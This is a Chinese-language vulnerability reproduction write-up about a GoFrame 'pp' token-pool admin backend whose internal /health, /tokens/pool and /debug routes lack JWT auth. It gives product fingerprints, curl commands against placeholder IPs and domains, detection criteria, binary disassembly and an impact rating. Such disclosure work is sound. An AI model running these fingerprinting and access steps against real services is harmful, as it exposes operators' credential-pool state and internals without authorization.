# GoFrame pp token 池后台：RegisterInternal 内部前缀整组漏挂 JWTAuth（IP 直连 + 公网域名 443 vhost 双入口）

## 1. 适用面与指纹

- 产品：GoFrame 写的「token 池管理后台」，产品名 `pp`，独立监听高位端口（常见 8000），与主站同源主机。
- 实测版本：`4.11.20`（`/admin-api/info` 返回 `{"device_id":...,"start_at":...,"version":"4.11.20"}`）。
- 框架指纹：`Server: GoFrame HTTP Server`；每个响应都带 `Trace-Id: <32位hex>`（用于确认命中的是同一后端进程）。
- 前端形态：Vite 打包的 SPA，任意未注册路径统一回落 `<!doctype html>` 首页；`/admin-api/**` 是真实 API 前缀。
- **入口形态（重要）**：除 `IP:8000` 直连外，同机 nginx 可能另起 443 vhost 把整站原样回源到同一进程
  （实测形态：`Server: nginx` + `content-type: application/json` + GoFrame `trace-id` 头同时出现）。
  此时源 IP 白名单 / 8000 端口封禁对域名入口完全无效。

## 2. 漏洞结构（一句话）

管理后台在 `/admin-api` 上统一挂了 JWTAuth（37 条只读路由全 401），但同一进程内由 `RegisterInternal` 注册的
`/health`、`/tokens/pool`、`/debug` 三组前缀位于根分组 `s.Group(prefix="/")` 上，只挂了一个
`HOOK_BEFORE_SERVE` 钩子式中间件，**没有 JWTAuth**，因此零凭据匿名可读。

这是「鉴权只覆盖了一个分组」的漏挂，不是语义上公开的接口。

## 3. 前置条件

- 目标高位端口公网可达，**或**存在可解析的公网域名 / nginx vhost 回源到该端口（两者任一即可）。
- 无需任何账号 / Cookie / Authorization。
- `curl --noproxy '*'` 直连；走本机或平台 mitm 代理会改写响应，是本类目标最常见的假阴性来源。
- 全程只读 GET，串行 ≥3s，不触发任何写 / 改配置 / 重启动作。

## 4. 复现步骤

### 4.1 入口 A：IP 直连（主判据三条前缀）

```bash
UA='Mozilla/5.0'
T=http://<TARGET_IP>:<PORT>

# ① 健康检查
curl -sS --noproxy '*' -A "$UA" -D - -o health.body \
     -w '\n[%{http_code} %{size_download}]\n' "$T/health"

# ② 凭据池运行态
curl -sS --noproxy '*' -A "$UA" -D - -o pool.body \
     -w '\n[%{http_code} %{size_download}]\n' "$T/tokens/pool"

# ③ 调试端点
curl -sS --noproxy '*' -A "$UA" -D - -o debug.body \
     -w '\n[%{http_code} %{size_download}]\n' "$T/debug"
```

期望（语义判据，字节数因实例而异）：

- `/health` → `200` + `application/json` + `{"status":"ok"}`
- `/tokens/pool` → `200` + JSON 字典：键为 32 位 hex 池条目 ID，值含
  `created_at` / `expired_at`（纳秒级）、`original_size` / `current_size`、`platform`、`model`
- `/debug` → `200` + `{"a":<计数>,"b":"<64位hex 二进制 SHA256>"}`

### 4.2 入口 B：公网域名 443（入口升级，必测）

```bash
DOMAIN=<公网域名>
ORIGIN=<回源 IP>
UA='Mozilla/5.0'

curl -k -sS --noproxy '*' --resolve "$DOMAIN:443:$ORIGIN" -A "$UA" \
     -D domain_tokens.hdr -o domain_tokens.body \
     -w '\n[%{http_code} %{size_download}B]\n' "https://$DOMAIN/tokens/pool"

curl -k -sS --noproxy '*' --resolve "$DOMAIN:443:$ORIGIN" -A "$UA" \
     -D domain_debug.hdr -o domain_debug.body \
     -w '\n[%{http_code} %{size_download}B]\n' "https://$DOMAIN/debug"
```

判定「域名与 IP 是同一后端」的三要素比对（缺一不可）：

| 路径 | 域名侧 | IP 侧 | 结论 |
| --- | --- | --- | --- |
| `/tokens/pool` | 200 / N B / md5=X | 200 / N B / md5=X | 逐字节同体 ⇒ 同一处理分支 |
| `/debug` | 200 / 78 B / md5=Y | 200 / 78 B / md5=Y | `b` 字段（二进制 SHA256）必须相同 ⇒ 同一进程 |

实测样例（可作对照模板）：
`/tokens/pool` 两侧均 `200 / 2B / md5=99914b932bd37a50b983c5e7c90ae93b / {}`；
`/debug` 两侧均 `200 / 78B / md5=188c0a3c5c407073544a4fa0c83ee1ea`，
body `{"a":0,"b":"c0e1b71d9060203ffd24b375f0f555738caf433af1ea00105a0cc52a948fe100"}`。

域名侧响应头特征：`server: nginx`、`content-type: application/json`、`trace-id: <32hex>`、
`access-control-allow-origin: *`、`access-control-allow-credentials: true`。
（ACAO:* + ACAC:true 是浏览器规范禁止的组合，危害低于任意 Origin 反射，不要写成可跨域带凭据读取。）

### 4.3 证明 /tokens/pool 是实时状态

间隔 ≥3s 再打一次 `/tokens/pool`，比对 `created_at` / `expired_at`：

- 时间戳前移、或键集合变化 → 读到的是进程内 token 池的当前快照，不是缓存页或静态伪造。
- 实测刷新窗口约 5 分钟（`created_at` 到 `expired_at` 相差 300s），可据此推算池刷新节奏、容量与上游供给线路。

### 4.4 同刻双基线（缺一不可）

```bash
# 鉴权在位基线
curl -sS --noproxy '*' -D - -o /dev/null \
     -w '[%{http_code} %{size_download}]B\n' "$T/admin-api/settings"
# → 401 / 25B / {"detail":"Unauthorized"}

# 未注册路径基线（SPA 兜底）
curl -sS --noproxy '*' -D - -o /dev/null \
     -w '[%{http_code} %{size_download}]B\n' "$T/admin-api/zzz_rand<随机5位>"
# → 404 / ~13KB / <!doctype html> ...

# 子路径不存在的负控
curl -sS --noproxy '*' -D - -o /dev/null \
     -w '[%{http_code} %{size_download}]B\n' "$T/tokens/pool/<池条目ID>"
# → 404 / ~13KB / 与上一条同 md5（无子路径路由）
```

Body 长度与 md5 是**实例相关**的，判定只认语义：

| 语义 | 判据 |
| --- | --- |
| 200 数据面 | `Content-Type: application/json` + 业务 JSON（version / 池条目 / 计数） |
| 401 鉴权面 | `{"detail":"Unauthorized"}` |
| SPA 回落 | `<!doctype html>` 的大 HTML |

## 5. 判定口径

三条同时成立才算命中：

1. `/health`、`/tokens/pool`、`/debug` 均为 `200` 且 `Content-Type: application/json`；
2. 响应体是业务 JSON（`status` / 池条目 / `a`+`b`），不是 200 的 SPA HTML；
3. 同刻 `/admin-api/settings` 为 401、随机路径落 SPA 兜底 → 既不是整站无鉴权，也不是反代全量兜底。

若走入口 B，再加第 4 条：域名侧与 IP 侧同路径的「状态码 + 字节数 + md5」完全一致。

## 6. 源码级根因（离线 ELF 反汇编）

样本：`app/tokens`（Go 1.27.0 ELF），`RegisterInternal @0x19bddc0`：

```
0x19bdde1 call 0xb3a9a0                    ; 取 ghttp.Server 指针
0x19bdeab call 0xaa9700 (rbx=0x3f9b660, rcx=0x41c7460)
          ; s.Group(prefix="/", middleware=[1 项 0x3f9b660])
          ; 该 prefix 常量结构内含 "/*"(len=2) 与 "HOOK_BEFORE_SERVE"(len=17)
0x19bdecf call 0xaac020 path="/health"      handler=0x3938ca0
0x19bdef3 call 0xaac020 path="/tokens/pool" handler=0x3938ca0
0x19bdf17 call 0xaac020 path="/debug"       handler=0x3938ca0
```

- 三次注册的 middleware 参数均为同一闭包链 `0x3938ca0`，**无 JWTAuth**；
  对比 `RegisterAdmin` 的 `/admin-api` 分组挂 `.func1`（JWTAuth）。
- `/tokens/pool` handler → `dao.(*TokenPool).GetAllPool` → 直接 `WriteJson`，无参数校验、无权限判定。
- `/debug` handler → `os.executable` + `os.OpenFile` 打开自身二进制 → `crypto/sha256` → `{"a":计数,"b":hex}`。

## 7. 影响与定级

- `/tokens/pool` 是核心资源「凭据池」的运行态只读视图，泄露：
  池条目 ID（32 位 hex，疑似 token 摘要）、池容量 `original_size`/`current_size`、
  上游平台与上游模型、纳秒级 `created_at`/`expired_at`。
  → 可推算池刷新节奏、容量与上游供给线路，为针对该池的定时抢占 / 耗尽类验证提供精确时间面。
- `/debug` 泄露服务端二进制 SHA256 与内部调试计数，可用于精确版本指纹与变更监测。
- **入口放大效应（定级关键）**：当同一未鉴权面挂在可解析公网域名的标准 443 上时，
  它不再是「需要先扫出高位端口的直连面」，而是长期暴露的公网入口；
  源 IP 白名单 / 端口封禁 / 直连封禁对域名路径无效。
- 叠加同进程 `/debug/pprof/` 未认证（历史 finding，可匿名导出约 1.9MB 堆快照、采集 CPU/trace）时，
  按公网长期暴露面重算为 **high**。
  边界：pprof 经域名未在同一轮复测，属同进程结构推断，主张时须注明。
- 未取得任何 token/密钥明文、未取得身份、无写面、无资金影响。
  若后续发现 `/tokens/pool` 支持 POST/PUT 更新方法，或其返回体含 token 明文，应进一步升级。

## 8. 证伪条件

若 `/health`、`/tokens/pool`、`/debug` 任一返回：

- `401` + `{"detail":"Unauthorized"}`（鉴权在位），或
- `404` + SPA 兜底页（未注册 / 被下线路由），

则「内部前缀无鉴权」不成立。

若域名侧与 IP 侧同路径的「状态码 / 字节数 / md5」任一不一致，则「同一后端原样代理」不成立，
该域名可能挂的是另一套实例或前置改写了响应。

## 9. 失败时的常见原因

- 三条全 404 + 大 HTML：路径前缀不对，或该实例没注册这三条内部路由。换端口 / 换实例族再试，不要直接下「已修复」结论。
- 三条全 401：内部前缀已被纳入 JWTAuth 分组，或前置反代加了鉴权层。
- 只有 `/health` 200、另两条 404：可能是别的框架 / 别的产品的健康检查，先用 `/admin-api/info` 确认是 pp。
- 走代理后 200 但正文是网关页 / CRS 页：mitm 或前置改写，加 `--noproxy '*'` 重打。
- 域名侧 200 但 md5 与 IP 侧不同：该 vhost 回源到别的实例，不能据此声称「域名绕过」。
- 域名侧 404/SPA 但 IP 侧 200：vhost 只代理了部分路径，或 `Host`/SNI 不对；先用 `--resolve` 固定 SNI 与 Host。
- `/tokens/pool` 返回 `{}`：池当前为空，仍属非预期命中（200 + JSON），可隔几分钟再取；
  **不要再用历史固定字节数（如 245B/204B）当判据**，那是某次池非空时的快照。
- 32 位 hex 键是池条目 ID（疑似 token 摘要），**不是可直接调用的 token 明文**，不要拿它当凭据去打上游。

## 10. 基线漂移记录（必须遵守）

`/tokens/pool` 的输出随池状态变化：同一实例在池非空时为几百字节的多条目字典，
池空时为 `200 / 2B / {}`。因此：

- 判据只认「`200` + `Content-Type: application/json` + `Trace-Id` 头 + 业务 JSON 语义」；
- **不得**再用「245B / 204B / 含 `platform=codex`、`model=gpt-5.6-terra` 的条目 ID」作为命中条件；
- 若需证明是实时状态，用两次采样的时间戳变化或键集合变化，而不是固定字节数。